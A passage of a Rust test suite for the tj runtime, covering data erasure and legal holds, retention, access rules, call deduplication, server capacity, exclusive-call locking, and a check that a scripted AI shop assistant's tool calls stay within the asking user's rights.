    // The waiting erasure survives a restart, and happens when the hold ends.
    let mut rt = kept(&store, 10.0 * DAY);
    assert!(erased_outputs(&rt.handle(10.0 * DAY, Input::Tick)).is_empty());
    let out = rt.handle(31.0 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Invoice/user:ana".into(), "erase after hold".into())]);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Invoice/user:ana"]["amount"], json!(0));
}

/// A store that notes what it was asked to forget, and cannot read it until it is written again
/// (an encrypted store destroys those keys).
#[derive(Clone, Default)]
struct Forgetful(Shared, Rc<RefCell<Vec<String>>>, Rc<RefCell<std::collections::HashSet<String>>>);

impl Store for Forgetful {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        if self.2.borrow().contains(key) {
            return Err("cannot decrypt the record".into());
        }
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.2.borrow_mut().remove(key);
        self.0.save(key, value)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn forget(&mut self, key: &str) -> Result<(), String> {
        self.1.borrow_mut().push(key.to_string());
        self.2.borrow_mut().insert(key.to_string());
        Ok(())
    }
}

#[test]
fn someone_who_deleted_their_object_and_is_then_erased_can_come_back() {
    let src = r#"const lawfulBasis = { account: "contract" }
@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") set(e: string) { this.email = e }
  @allow("owner") end() { this.delete() }
}"#;
    let store = Forgetful::default();
    let boot = |now: f64| Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let ana = || who("user:ana", &[]);
    let mut rt = boot(0.0);
    call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["a@x.test"]), ana()).unwrap();
    call_as(&mut rt, 2.0, "Account/user:ana", "end", json!([]), ana()).unwrap();
    rt.erase_subject("user:ana", None).unwrap_or_else(|e| panic!("{e:?}"));
    call_as(&mut boot(3.0), 4.0, "Account/user:ana", "set", json!(["b@x.test"]), ana()).unwrap();
}

/// A store with one record that cannot be read until it is written again: because its key
/// was destroyed (an erasure that could not finish, or a copy restored from a backup) when
/// the flag says so, or because the disk fails.
#[derive(Clone, Default)]
struct Spoiled(Shared, Rc<RefCell<Option<String>>>, Rc<std::cell::Cell<bool>>);

impl Store for Spoiled {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        if self.1.borrow().as_deref() == Some(key) {
            return Err("cannot decrypt the record".into());
        }
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        if self.1.borrow().as_deref() == Some(key) {
            *self.1.borrow_mut() = None;
        }
        self.0.save(key, value)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn is_erased(&mut self, key: &str) -> Result<bool, String> {
        Ok(self.2.get() && self.1.borrow().as_deref() == Some(key))
    }
}

#[test]
fn erasing_again_overwrites_a_record_that_cannot_be_read() {
    let store = Spoiled::default();
    let boot = || Runtime::boot(compile(KEPT).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut boot(), 1000.0, "Account/user:ana", "set", json!(["a@example.com"]), who("user:ana", &[])).unwrap();
    *store.1.borrow_mut() = Some("Account/user:ana".into());
    let mut rt = boot();
    // A disk that fails to read is not an erased record: nothing is destroyed or overwritten.
    assert_eq!(rt.erase_subject("user:ana", None).err().map(|e| e.0), Some(503));
    assert!(store.0 .0.borrow().data["Account/user:ana"].contains("a@example.com"), "kept as it was");
    // A record whose key is gone is overwritten.
    store.2.set(true);
    let e = rt.erase_subject("user:ana", None).unwrap();
    assert_eq!(e.erased, ["Account/user:ana"]);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Account/user:ana"]["email"], json!(""));
}

#[test]
fn erasing_destroys_the_stored_copies_keys_and_holds_wait() {
    let store = Forgetful::default();
    let boot = |now: f64| Runtime::boot(compile(KEPT).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let mut rt = boot(0.0);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1000.0, "Invoice/user:ana", "bill", json!([120]), ana()).unwrap();
    call_as(&mut rt, 1000.0, "Account/user:ana", "set", json!(["a@example.com"]), ana()).unwrap();
    rt.erase_subject("user:ana", None).unwrap();
    assert_eq!(*store.1.borrow(), ["Account/user:ana"], "the held invoice keeps its key");

    // When the hold ends, its key goes too, and the audit log may forget the person.
    let out = rt.handle(31.0 * DAY, Input::Tick);
    assert_eq!(*store.1.borrow(), ["Account/user:ana", "Invoice/user:ana"]);
    assert!(out.iter().any(|o| matches!(o, Output::Erased { reason, forget: true, .. } if reason == "erase after hold")), "{out:?}");

    // Retention of an active person's old data destroys that object's key, but does not make
    // the audit log forget them.
    call_as(&mut rt, 32.0 * DAY, "Visit/user:bo", "set", json!(["Taif"]), who("user:bo", &[])).unwrap();
    let out = rt.handle(33.5 * DAY, Input::Tick);
    assert!(out.iter().any(|o| matches!(o, Output::Erased { reason, forget: false, .. } if reason == "retain")), "{out:?}");
    assert!(store.1.borrow().contains(&"Visit/user:bo".to_string()));

    // Reading an erased object writes nothing, and starts no clock.
    let before = store.0 .0.borrow().data["Account/user:ana"].clone();
    let mut rt = boot(34.0 * DAY);
    state(&mut rt, 34.0 * DAY, "Account/user:ana");
    assert_eq!(store.0 .0.borrow().data["Account/user:ana"], before);
}

#[test]
fn erasing_a_person_reaches_shared_objects() {
    let store = Shared::default();
    let mut rt = kept(&store, 0.0);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1000.0, "Board/main", "later", json!([]), ana()).unwrap();
    // A call made once keeps a keyed hash of the caller, not the id, and still matches repeats.
    let add = |reply: u64| Input::Call { object: "Account/user:ana".into(), method: "set".into(), args: vec![json!("a@example.com")], reply: Some(reply), call: Some("c-1".into()), caller: ana() };
    rt.handle(1000.0, add(1));
    assert!(replies(&rt.handle(2000.0, add(2)))[0].3.is_none(), "a repeat gets the first result");
    let record = store.0.borrow().data["Account/user:ana"].clone();
    assert!(record.contains("\"calls\"") && !record.contains("user:ana"), "{record}");

    rt.erase_subject("user:ana", None).unwrap();
    let board = store.0.borrow().data["Board/main"].clone();
    assert!(!board.contains("user:ana") && board.contains("\"alarms\":[]"), "the person's alarm on a shared object is gone: {board}");
    rt.handle(6.0 * DAY, Input::Tick);
    assert_eq!(state(&mut rt, 6.0 * DAY, "Board/main")["pings"], json!(0));

    // Call records are kept 72 hours; after that a repeat runs again.
    let mut rt = kept(&store, 0.0);
    rt.handle(10.0 * DAY, add(3));
    let calls = |s: &Shared| s.0.borrow().data["Account/user:ana"].matches("\"id\":\"c-1\"").count();
    assert_eq!(calls(&store), 1);
    rt.handle(14.0 * DAY, Input::Call { object: "Account/user:ana".into(), method: "set".into(), args: vec![json!("b@example.com")], reply: Some(4), call: Some("c-2".into()), caller: ana() });
    assert_eq!(calls(&store), 0, "the old record aged out");
}

#[test]
fn a_call_id_belongs_to_one_caller_and_one_call() {
    let mut rt = server(GUARDED, false);
    let add = |caller: Option<Caller>, text: &str, reply: u64| Input::Call { object: "Board/main".into(), method: "add".into(), args: vec![json!(text)], reply: Some(reply), call: Some("c-1".into()), caller };
    let status = |out: Vec<Output>| out.into_iter().find_map(|o| if let Output::Reply { status, error, .. } = o { Some((status, error)) } else { None }).unwrap();
    assert_eq!(status(rt.handle(1.0, add(who("user:ana", &[]), "a", 1))), (None, None));
    assert_eq!(status(rt.handle(2.0, add(who("user:ana", &[]), "a", 2))), (None, None), "a true repeat gets the first result");
    assert_eq!(status(rt.handle(3.0, add(who("user:bo", &[]), "a", 3))).0, Some(422), "another caller never gets the stored result");
    assert_eq!(status(rt.handle(4.0, add(who("user:ana", &[]), "b", 4))).0, Some(422), "nor do other arguments");
    assert_eq!(state(&mut rt, 5.0, "Board/main")["notes"], json!(["a"]));
    // A refused call is not recorded: the id stays free.
    let clear = Input::Call { object: "Board/main".into(), method: "clear".into(), args: vec![], reply: Some(6), call: Some("c-2".into()), caller: who("", &[]) };
    assert_eq!(status(rt.handle(6.0, clear)).0, Some(403));
    assert_eq!(status(rt.handle(7.0, Input::Call { object: "Board/main".into(), method: "clear".into(), args: vec![], reply: Some(7), call: Some("c-2".into()), caller: who("key:sync", &["staff"]) })), (None, None));
}

#[test]
fn a_full_server_unloads_idle_objects_and_refuses_only_when_the_rest_are_busy() {
    let src = r#"let kept: any = null
@server @read("anyone") object Board {
  notes: string[] = []
  seen: number = 0
  @allow("anyone") add(text: string) { this.notes.push(text) }
  @allow("anyone") later() { this.schedule(1000, "note") }
  private note() { this.notes.push("on time") }
  @allow("anyone") keep() { kept = this.notes }
  @allow("anyone") async wait() { const r = await fetch("https://x.test/"); this.notes.push("waited") }
  @allow("anyone") kept(): number { return kept.length }
}"#;
    let store = Shared::default();
    let opts = Options { server: true, render: false, max_objects: 4, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts).unwrap().0;
    let anon = || who("", &[]);
    let loaded = |rt: &Runtime| rt.stats()["objects"].as_object().unwrap().values().map(|n| n.as_u64().unwrap()).sum::<u64>();
    // Ids made up by strangers no longer fill the server.
    for i in 0..50 {
        call_as(&mut rt, 1.0, &format!("Board/{i}"), "add", json!(["x"]), anon()).unwrap();
        assert!(loaded(&rt) <= 4);
    }
    // What was unloaded comes back as it was, and its change number goes on.
    call_as(&mut rt, 2.0, "Board/0", "add", json!(["y"]), anon()).unwrap();
    assert_eq!(state(&mut rt, 2.0, "Board/0")["notes"], json!(["x", "y"]));

    // Busy ones stay: an alarm, a call that waits, a list held elsewhere, and a repeat.
    call_as(&mut rt, 1_000_000.0, "Board/alarm", "later", json!([]), anon()).unwrap();
    call_as(&mut rt, 1_000_000.0, "Board/held", "keep", json!([]), anon()).unwrap();
    let wait = |n: &str, r| Input::Call { object: format!("Board/{n}"), method: "wait".into(), args: vec![], reply: Some(r), call: None, caller: anon() };
    let out = rt.handle(1_000_000.0, wait("w1", 5));
    let fetched = out.iter().find_map(|o| if let Output::Effect { id, .. } = o { Some(*id) } else { None }).unwrap();
    rt.handle(1_000_000.0, wait("w2", 6));
    assert_eq!(call_as(&mut rt, 1_000_001.0, "Board/new", "add", json!(["x"]), anon()).unwrap_err().0, Some(503));
    call_as(&mut rt, 1_000_001.0, "Board/held", "add", json!(["z"]), anon()).expect("loaded objects stay reachable");
    assert_eq!(call_as(&mut rt, 1_000_001.0, "Board/held", "kept", json!([]), anon()).unwrap(), json!(1), "the same list");
    rt.handle(1_000_002.0, answered(fetched, json!({ "status": 200, "headers": {}, "body": "" })));
    assert_eq!(state(&mut rt, 1_000_002.0, "Board/w1")["notes"], json!(["waited"]));
    rt.handle(1_001_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 1_001_000.0, "Board/alarm")["notes"], json!(["on time"]));
    // And there is room again.
    call_as(&mut rt, 1_002_000.0, "Board/new", "add", json!(["x"]), anon()).unwrap();
}

#[test]
fn a_deleted_object_nobody_outside_could_read_leaves_no_record() {
    let src = r#"@server object Job {
  n: number = 0
  set(n: number) { this.n = n }
  done() { this.delete() }
}
@server @read("anyone") object Card {
  n: number = 0
  set(n: number) { this.n = n }
  done() { this.delete() }
}
@server @read("anyone") object Api {
  @allow("anyone") make() { Job.get("a").set(1); Card.get("a").set(1) }
  @allow("anyone") end() { Job.get("a").done(); Card.get("a").done() }
  @allow("anyone") again() { Job.get("a").set(2) }
  @allow("anyone") jobs(): number { return Job.all().length }
}"#;
    let store = Shared::default();
    let boot = || boot_as(src, store.clone(), 0.0, true).0;
    let has = |k: &str| store.0.borrow().data.contains_key(k);
    let mut rt = boot();
    let api = |rt: &mut Runtime, m: &str| call_as(rt, 1.0, "Api/x", m, json!([]), who("", &[])).unwrap();
    api(&mut rt, "make");
    assert!(has("Job/a") && has("Card/a"));
    api(&mut rt, "end");
    // Devices may hold a copy of the card, so its record stays to tell them.
    assert!(!has("Job/a") && has("Card/a"));
    assert_eq!(api(&mut rt, "jobs"), json!(0));
    let mut rt = boot();
    assert_eq!(api(&mut rt, "jobs"), json!(0));
    api(&mut rt, "again");
    assert_eq!(api(&mut rt, "jobs"), json!(1));
    assert!(has("Job/a"));
}

#[test]
fn losing_a_role_drops_what_only_that_role_could_read() {
    let (mut device, _) = boot_as(BOARD, Shared::default(), 0.0, false);
    device.handle(0.0, Input::Identity { user: Some("user:ana".into()), roles: vec!["staff".into()] });
    device.handle(1.0, Input::Sync { object: "Board/b".into(), state: json!({ "notes": ["staff only"] }), seq: Some(5) });
    let out = device.handle(2.0, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Board/b")), "read again under the new roles: {out:?}");
    assert_eq!(state(&mut device, 3.0, "Board/b")["notes"], json!([]));
}

#[test]
fn signing_in_as_someone_else_drops_their_queued_calls_and_replicas() {
    let store = Shared::default();
    let (mut device, _) = boot_as(BOARD, store.clone(), 0.0, false);
    device.handle(0.0, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    device.handle(1.0, Input::Sync { object: "Board/b".into(), state: json!({ "notes": ["ana's"] }), seq: Some(5) });
    let sent = server_calls(&device.handle(2.0, note("from ana")));
    device.handle(3.0, Input::EffectDone { id: sent[0].0, ok: None, error: Some("offline".into()), field: None, unreachable: true });

    let out = device.handle(4.0, Input::Identity { user: Some("user:bo".into()), roles: Vec::new() });
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Board/b")), "replicas start over: {out:?}");
    assert_eq!(state(&mut device, 5.0, "Board/b")["notes"], json!([]), "ana's data is gone");
    assert!(server_calls(&device.handle(9000.0, Input::Tick)).is_empty(), "ana's queued call is never sent as bo");
    assert_eq!(reply(&device.handle(9000.0, Input::Inspect { reply: Some(1) })).unwrap()["outbox"], json!([]));
}

#[test]
fn rule_mistakes_are_compile_errors() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| format!("{} | {}", d.message, d.hint.clone().unwrap_or_default())).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    assert!(msg("@server object A { @allow(\"anyone\") f() {} }").contains("can be called remotely but not read"));
    assert!(msg("@read(\"everyone!\") object A {}").contains("is not a rule word or role"));
    assert!(msg("@read(\"system\") object A {}").contains("reserved"));
    assert!(msg("@read() object A {}").contains("at least one rule word"));
    assert!(msg("@read(\"anyone\") object A { @allow(\"anyone\") private f() {} }").contains("private methods cannot be called remotely"));
    assert!(msg("object A { f() { caller = 1 } }").contains("'caller' cannot be changed"));
    assert!(msg("const caller = 1").contains("'caller' is built in"));
    assert!(msg("object A { f() { invoke(\"A/a\", \"f\", []) } }").contains("is for plugin modules"), "apps cannot act as someone through invoke");
    assert!(msg("object A { @exclusive(\"x\") f() {} }").contains("@exclusive takes no arguments"));
    assert!(msg("object A { @exclusive @exclusive f() {} }").contains("repeated decorator @exclusive"));
    // Personal data.
    assert!(msg("object A { @pii(\"contact\", \"account\") email: string = \"\" }").contains("personal data lives in @server objects"));
    assert!(msg("@server object A { @pii(\"emails\", \"account\") email: string = \"\" }").contains("'emails' is not a personal-data category | use one of: contact"));
    assert!(msg("@server object A { @pii(\"contact\") email: string = \"\" }").contains("say what 'email' is for"));
    assert!(msg("@server object A { @pii(\"contact\", \"for ads\") email: string = \"\" }").contains("say what 'email' is for"));
    assert!(msg("@server object A { @pii(contact, \"x\") email: string = \"\" }").contains("as strings"));
    assert!(msg("@server object A { @pii(\"contact\", \"a\") @pii(\"contact\", \"b\") email: string = \"\" }").contains("repeated field decorator"));
    assert!(msg("@server object A { @every(\"1s\") n: number = 0 }").contains("fields take @pii"));
    // Retention and legal holds.
    assert!(msg("@retain(\"30d\") object A { n: number = 0 }").contains("@retain is for @server objects"));
    assert!(msg("@server @retain(\"soon\") object A { n: number = 0 }").contains("@retain takes a duration"));
    assert!(msg("@server @retain(\"30d\", \"opened\") object A { n: number = 0 }").contains("\"created\" or \"changed\""));
    assert!(msg("@server @legalHold() object A { n: number = 0 }").contains("@legalHold needs one duration"));
}

/// An example app, examples/<name>: app.tj and the other files of its folder, as a bundle.
fn example(name: &str) -> String {
    let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples").join(name);
    let mut files: Vec<(String, String)> = std::fs::read_dir(&dir)
        .unwrap_or_else(|e| panic!("{}: {e}", dir.display()))
        .filter_map(|e| e.ok().map(|e| e.path()))
        .filter(|p| p.extension().is_some_and(|x| x == "tj"))
        .map(|p| (p.file_name().unwrap().to_string_lossy().into_owned(), std::fs::read_to_string(&p).unwrap()))
        .collect();
    let locales_dir = dir.join("locales");
    if let Ok(entries) = std::fs::read_dir(&locales_dir) {
        for p in entries.filter_map(|e| e.ok().map(|e| e.path())).filter(|p| p.extension().is_some_and(|x| x == "json")) {
            let rel = format!("locales/{}", p.file_name().unwrap().to_string_lossy());
            files.push((rel, std::fs::read_to_string(&p).unwrap()));
        }
    }
    let packages_dir = dir.join(".tj-packages");
    if let Ok(entries) = std::fs::read_dir(&packages_dir) {
        for p in entries.filter_map(|e| e.ok().map(|e| e.path())) {
            let plugin_file = p.join("plugin.tj");
            if p.is_dir() && plugin_file.is_file() {
                let pkg = p.file_name().unwrap().to_string_lossy();
                files.push((format!("tj:{pkg}"), std::fs::read_to_string(&plugin_file).unwrap()));
            }
        }
    }
    files.sort_by_key(|(n, _)| (n != "app.tj", n.clone()));
    tj_core::modules::bundle(&files)
}

#[test]
fn the_shop_assistant_acts_within_the_askers_rights() {
    let (mut server, _) = boot_as(&example("durable-cart"), Shared::default(), 0.0, true);
    let plugin = |out: &[Output]| {
        out.iter()
            .find_map(|o| match o {
                Output::Effect { id, effect: Effect::Plugin { plugin, method, args } } => Some((*id, plugin.clone(), method.clone(), args.clone())),
                _ => None,
            })
            .expect("a plugin call")
    };
    let ask = |text: &str, caller: Option<Caller>| Input::Call { object: "Assistant/demo".into(), method: "ask".into(), args: vec![json!(text), json!("ana")], reply: None, call: None, caller };
    let reply = |calls: Json, text: &str| json!({ "text": text, "calls": calls, "stop": if calls.as_array().unwrap().is_empty() { "end_turn" } else { "tool_use" }, "raw": [{ "type": "text", "text": text }] });

    // A shopper asks for tea and a restock: the agent may add tea for them, not restock.
    let (id, name, method, args) = plugin(&server.handle(1.0, ask("a tea, and restock the pots", who("", &[]))));
    assert_eq!((name.as_str(), method.as_str()), ("ai", "complete"));
    assert_eq!(args["messages"], json!([{ "role": "user", "text": "a tea, and restock the pots" }]));
    assert!(args["system"].as_str().unwrap().contains("Green tea") && args["tools"][2]["name"] == "restock");
    let calls = json!([{ "id": "t1", "name": "add", "input": { "sku": "tea", "name": "mallory" } }, { "id": "t2", "name": "restock", "input": { "sku": "pot", "qty": 5 } }]);
    let (id2, _, _, args2) = plugin(&server.handle(2.0, answered(id, reply(calls, ""))));
    let results = &args2["messages"][2]["results"];
    assert_eq!(results[0], json!({ "id": "t1", "output": "done" }));
    assert!(results[1]["output"].as_str().unwrap().starts_with("not allowed") && results[1]["error"] == json!(true), "the rules apply to the agent as to the shopper: {results}");
    server.handle(3.0, answered(id2, reply(json!([]), "Added a tea; only staff may restock.")));

    let cart = state(&mut server, 4.0, "Cart/demo");
    assert_eq!((cart["lines"][0]["sku"].clone(), cart["changedBy"].clone()), (json!("tea"), json!("ana (via the assistant)")), "the name is fixed by the app, not the model");
    assert_eq!(state(&mut server, 4.0, "Shelf/main")["products"][2]["stock"], json!(2));
    let lines = state(&mut server, 4.0, "Assistant/demo")["lines"].clone();
    assert_eq!(lines, json!([{ "who": "ana", "text": "a tea, and restock the pots" }, { "who": "assistant", "text": "Added a tea; only staff may restock." }]));

    // The same request from staff restocks.
    let (id3, _, _, _) = plugin(&server.handle(5.0, ask("restock the pots", who("key:sync", &["staff"]))));
    let restock = json!([{ "id": "t3", "name": "restock", "input": { "sku": "pot", "qty": 5 } }]);
    let (id4, _, _, args4) = plugin(&server.handle(6.0, answered(id3, reply(restock, ""))));
    assert_eq!(args4["messages"].as_array().unwrap().last().unwrap()["results"][0]["output"], json!("done"));
    server.handle(7.0, answered(id4, reply(json!([]), "Restocked.")));
    assert_eq!(state(&mut server, 8.0, "Shelf/main")["products"][2]["stock"], json!(7));

    // A model's arguments are checked like any from outside: text where a number belongs is
    // refused before the method runs.
    let (id5, _, _, _) = plugin(&server.handle(9.0, ask("restock lots of pots", who("key:sync", &["staff"]))));
    let wrong = json!([{ "id": "t5", "name": "restock", "input": { "sku": "pot", "qty": "lots" } }]);
    let (_, _, _, args6) = plugin(&server.handle(10.0, answered(id5, reply(wrong, ""))));
    let result = &args6["messages"].as_array().unwrap().last().unwrap()["results"][0];
    assert!(result["output"].as_str().unwrap().contains("`qty` must be a number") && result["error"] == json!(true), "{result}");
    assert_eq!(state(&mut server, 11.0, "Shelf/main")["products"][2]["stock"], json!(7));
}

const TURNS: &str = r#"
@server object Counter {
  n: number = 0
  log: string[] = []
  @exclusive async bump(tag: string) {
    const v = this.n
    await fetch("https://example.com/" + tag)
    this.n = v + 1
    this.log.push(tag)
  }
  async loose(tag: string) {
    const v = this.n
    await fetch("https://example.com/" + tag)
    this.n = v + 1
  }
  peek() { this.log.push("peek") }
}
"#;

fn fetches(out: &[Output]) -> Vec<u32> {
    out.iter().filter_map(|o| if let Output::Effect { id, effect: Effect::Http { .. } } = o { Some(*id) } else { None }).collect()
}

/// A reply: its id, result, error and status.
type Answer = (u64, Option<Json>, Option<String>, Option<u16>);

fn replies(out: &[Output]) -> Vec<Answer> {
    out.iter().filter_map(|o| if let Output::Reply { reply, ok, error, status, .. } = o { Some((*reply, ok.clone(), error.clone(), *status)) } else { None }).collect()
}

fn trusted_call(object: &str, method: &str, args: Json, reply: u64, call: Option<&str>) -> Input {
    Input::Call { object: object.into(), method: method.into(), args: args.as_array().cloned().unwrap_or_default(), reply: Some(reply), call: call.map(String::from), caller: Some(Caller::trusted()) }
}

const FETCHED: fn() -> Json = || json!({ "status": 200, "headers": {}, "body": "" });

#[test]
fn exclusive_calls_take_turns_and_lose_no_updates() {
    let mut rt = server(TURNS, false);
    let a = fetches(&rt.handle(1.0, trusted_call("Counter/c", "bump", json!(["a"]), 1, None)));
    assert_eq!(a.len(), 1);
    assert!(fetches(&rt.handle(2.0, trusted_call("Counter/c", "bump", json!(["b"]), 2, None))).is_empty(), "b waits for a's turn");
    assert_eq!(rt.stats()["waiting"], json!({ "Counter": 1 }));
    // Methods that are not exclusive never wait.
    assert_eq!(replies(&rt.handle(3.0, trusted_call("Counter/c", "peek", json!([]), 3, None)))[0].0, 3);

    let out = rt.handle(4.0, answered(a[0], FETCHED()));
    assert_eq!(replies(&out).iter().map(|r| r.0).collect::<Vec<_>>(), vec![1], "a answers");
    let b = fetches(&out);
    assert_eq!(b.len(), 1, "then b starts");
    assert_eq!(replies(&rt.handle(5.0, answered(b[0], FETCHED())))[0].0, 2);
    let c = state(&mut rt, 6.0, "Counter/c");
    assert_eq!((c["n"].clone(), c["log"].clone()), (json!(2), json!(["peek", "a", "b"])));
    assert_eq!(rt.stats()["waiting"], json!({}));

    // The same interleaving without @exclusive loses an update.
    let x = fetches(&rt.handle(7.0, trusted_call("Counter/c", "loose", json!(["x"]), 7, None)));
    let y = fetches(&rt.handle(8.0, trusted_call("Counter/c", "loose", json!(["y"]), 8, None)));
    rt.handle(9.0, answered(x[0], FETCHED()));
    rt.handle(10.0, answered(y[0], FETCHED()));
    assert_eq!(state(&mut rt, 11.0, "Counter/c")["n"], json!(3), "4 calls, 3 counted: the race @exclusive prevents");
}

#[test]
fn an_agent_calling_back_into_its_own_object_does_not_wait_for_itself() {
    let src = r#"
import { act, Skill } from "tj:agent"

@server object Desk {
  notes: string[] = []
  @exclusive async ask(q: string) {
    const skills: Skill[] = [{ name: "note", object: "Desk/d", method: "note", description: "Write a note.", params: ["text"], input: { type: "object", properties: { text: { type: "string" } }, required: ["text"] }, fixed: {} }]
    const turn = await act("You keep notes.", [{ role: "user", text: q }], skills, 3)
    this.notes.push("answer: " + turn.text)
  }
  @exclusive note(text: string) { this.notes.push(text) }
}
"#;
    let (mut rt, _) = boot_as(src, Shared::default(), 0.0, true);
    let plugin = |out: &[Output]| out.iter().find_map(|o| if let Output::Effect { id, effect: Effect::Plugin { .. } } = o { Some(*id) } else { None });
    let model = |calls: Json, text: &str| json!({ "text": text, "calls": calls, "stop": if calls.as_array().unwrap().is_empty() { "end_turn" } else { "tool_use" }, "raw": [{ "type": "text", "text": text }] });

    let first = plugin(&rt.handle(1.0, trusted_call("Desk/d", "ask", json!(["one"]), 1, None))).expect("the model is asked");
    assert_eq!(plugin(&rt.handle(1.5, trusted_call("Desk/d", "ask", json!(["two"]), 2, None))), None, "a second question waits its turn");
    // The model asks for a tool that is a method of the same object: it belongs to the
    // asking call's chain, so it enters at once.
    let tool = json!([{ "id": "t1", "name": "note", "input": { "text": "from the agent" } }]);
    let out = rt.handle(2.0, answered(first, model(tool, "")));
    let second = plugin(&out).expect("the tool ran and the model is asked again");
    // A server's audit log hears of each tool the agent ran, as whom (here the trusted host).
    assert!(out.contains(&Output::Ran { object: "Desk/d".into(), method: "note".into(), by: "invoke".into(), caller: None, ok: true, ms: 0 }), "{out:?}");
    let out = rt.handle(3.0, answered(second, model(json!([]), "ok")));
    assert_eq!(replies(&out)[0].0, 1);
    assert!(plugin(&out).is_some(), "then the second question starts");
    assert_eq!(state(&mut rt, 4.0, "Desk/d")["notes"], json!(["from the agent", "answer: ok"]));
}

#[test]
fn calls_that_would_wait_for_each_other_fail_at_once() {
    let src = r#"
@server object X {
  @exclusive async m() {
    await fetch("https://example.com/x")
    Y.get("y").n()
    return "m done"
  }
  @exclusive p() { }
}
@server object Y {
  @exclusive async k() {
    await fetch("https://example.com/y")
    X.get("x").p()
  }
  @exclusive n() { }
}
"#;
    let mut rt = server(src, false);
    let ex = fetches(&rt.handle(1.0, trusted_call("X/x", "m", json!([]), 1, None)));
    let ey = fetches(&rt.handle(2.0, trusted_call("Y/y", "k", json!([]), 2, None)));
    // m holds X and now waits for Y, which k holds.
    assert!(replies(&rt.handle(3.0, answered(ex[0], FETCHED()))).is_empty());
    // k, holding Y, now wants X: a cycle. k fails at once, which frees Y, so m finishes.
    let out = replies(&rt.handle(4.0, answered(ey[0], FETCHED())));
    let k = out.iter().find(|r| r.0 == 2).expect("k answered");
    assert!(k.2.as_deref().unwrap_or("").contains("both would wait forever"), "{k:?}");
    let m = out.iter().find(|r| r.0 == 1).expect("m answered");
    assert_eq!(m.1, Some(json!("m done")));
}

#[test]
fn waits_are_bounded_and_timers_merge() {
    let src = r#"
@server object Slot {
  ticks: number = 0
  done: string[] = []
  @exclusive async hold() { await fetch("https://example.com/hold") }
  @exclusive take(tag: string) { this.done.push(tag) }
  @exclusive @every("1s") beat() { this.ticks += 1 }
}
"#;
    let mut rt = server(src, false);
    let held = fetches(&rt.handle(500.0, trusted_call("Slot/s", "hold", json!([]), 1, None)));
    assert!(replies(&rt.handle(600.0, trusted_call("Slot/s", "take", json!(["late"]), 2, Some("c1")))).is_empty());
    // Beats pile up behind the hold and merge into one.
    for now in [1500.0, 2500.0, 3500.0] {
        rt.handle(now, Input::Tick);
    }
    assert_eq!(rt.stats()["waiting"], json!({ "Slot": 2 }));

    // After 30 s the request gives up with 503; the beat keeps waiting.
    let out = replies(&rt.handle(30_700.0, Input::Tick));
    assert_eq!((out[0].0, out[0].3), (2, Some(503)), "{out:?}");
    assert!(out[0].2.as_deref().unwrap_or("").contains("Slot/s was busy for 30 s"), "{out:?}");
    assert_eq!(rt.stats()["waiting"], json!({ "Slot": 1 }));

    rt.handle(31_000.0, answered(held[0], FETCHED()));
    assert_eq!(state(&mut rt, 31_100.0, "Slot/s")["ticks"], json!(1), "the merged beat ran once");
    // The timed-out call was not recorded, so its retry runs.
    assert_eq!(replies(&rt.handle(31_200.0, trusted_call("Slot/s", "take", json!(["late"]), 3, Some("c1"))))[0].3, None);
    assert_eq!(state(&mut rt, 31_300.0, "Slot/s")["done"], json!(["late"]));

    // At most 100 calls wait per object (a waiting beat takes one place).
    fetches(&rt.handle(32_000.0, trusted_call("Slot/s", "hold", json!([]), 4, None)));
    for i in 0.. {
        let r = replies(&rt.handle(32_001.0, trusted_call("Slot/s", "take", json!([i.to_string()]), 10 + i, None)));
        if let Some(full) = r.first() {
            assert_eq!(full.3, Some(503), "{full:?}");
            break;
        }
        assert!(i < 100, "the queue never filled");
    }
    assert_eq!(rt.stats()["waiting"], json!({ "Slot": 100 }));
}

/// A store whose saves, or reads, or saves of keys that start with a text, can be made to fail, like a full or
/// broken disk.
#[derive(Clone, Default)]
struct Flaky(Shared, Rc<std::cell::Cell<bool>>, Rc<std::cell::Cell<bool>>, Rc<std::cell::RefCell<String>>);

impl Store for Flaky {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        if self.2.get() {
            return Err("permission denied".into());
        }
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.commit(&[(key.into(), Some(value.into()))])
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        let one = self.3.borrow().clone();
        self.0.commit_unless(writes, |key, _| (self.1.get() || (!one.is_empty() && key.starts_with(&one))).then(|| "disk full".into()))
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.remove(key)
    }
}

#[test]
fn a_failed_save_fails_the_call_and_changes_nothing() {
